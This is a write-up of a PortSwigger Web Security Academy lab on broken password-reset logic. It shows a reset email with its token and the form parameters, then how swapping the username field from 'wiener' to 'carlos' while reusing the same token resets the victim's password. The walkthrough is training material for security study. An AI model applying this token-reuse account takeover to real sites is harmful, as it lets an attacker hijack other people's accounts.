---
title: "Flawed Logic in Password Reset | PortSwigger"
description: >-
  Flawed Logic in Password Reset notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: key
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Flawed Logic in Password Reset

### Password Reset Broken Logic

The lab presents a vulnerability in the password reset mechanism. The objective is to reset the password for **Carlos** and then access its  My account  page. /
Identifier provided:

* **wiener:peter**
* Victim name: **carlos**

### Analysis and Steps

#### 1. Forgot Password Function

The application offers a recovery feature via  Forgot password.

<figure><img src="../../.gitbook/assets/{59329F4F-68B6-406A-80DC-7512DC57895F}.png" alt="" width="436"><figcaption></figcaption></figure>

From this section it is possible to change the email address associated with the account

<figure><img src="../../.gitbook/assets/{B0134D2A-71C9-4B46-A02F-ECE8D8E30759}.png" alt="" width="563"><figcaption></figcaption></figure>

#### 2. Receipt of Reset Email

<figure><img src="../../.gitbook/assets/{94555F78-AEF9-48D4-908D-2A9C3A417138}.png" alt=""><figcaption></figcaption></figure>

Once the email is changed, a message containing a reset link is sent. /
The email includes a temporary **token** in the URL:

```http
Sent:     2025-12-09 19:42:17 +0000
From:     "No reply" <no-reply@0ae200710383c04f868b0866005e0000.web-security-academy.net>
To:       wiener@exploit-0a46000003d9c0a086ee072901710023.exploit-server.net
Subject:  Account recovery

Hello!

Please follow the link below to reset your password.

https://0ae200710383c04f868b0866005e0000.web-security-academy.net/forgot-password?temp-forgot-password-token=nec3070jgtmwcvnxt5b0ipmdh9746umj

Thanks,
Support team
```

#### 3. Form Submission

By accessing this link, the application asks to enter a new password. /
The parameters sent are similar to:

```bash
temp-forgot-password-token=nec3070jgtmwcvnxt5b0ipmdh9746umj
username=wiener
new-password-1=test
new-password-2=test
```

<figure><img src="../../.gitbook/assets/{77097069-21AA-454D-BBB7-62E13FB4B5EA}.png" alt=""><figcaption></figcaption></figure>

#### 4. Exploitation of Defective Logic

The server does not check **not** that the token actually matches the user mentioned in the query. /
Simply replace the field **username=wiener** with **username=carlos**:

```bash
temp-forgot-password-token=nec3070jgtmwcvnxt5b0ipmdh9746umj
username=carlos
new-password-1=test
new-password-2=test
```

The application accepts the application, which allows to define a new password for Carlos.

<figure><img src="../../.gitbook/assets/{A10F3C95-2F8F-43BA-8B5C-BD7F82CF70C8}.png" alt=""><figcaption></figcaption></figure>
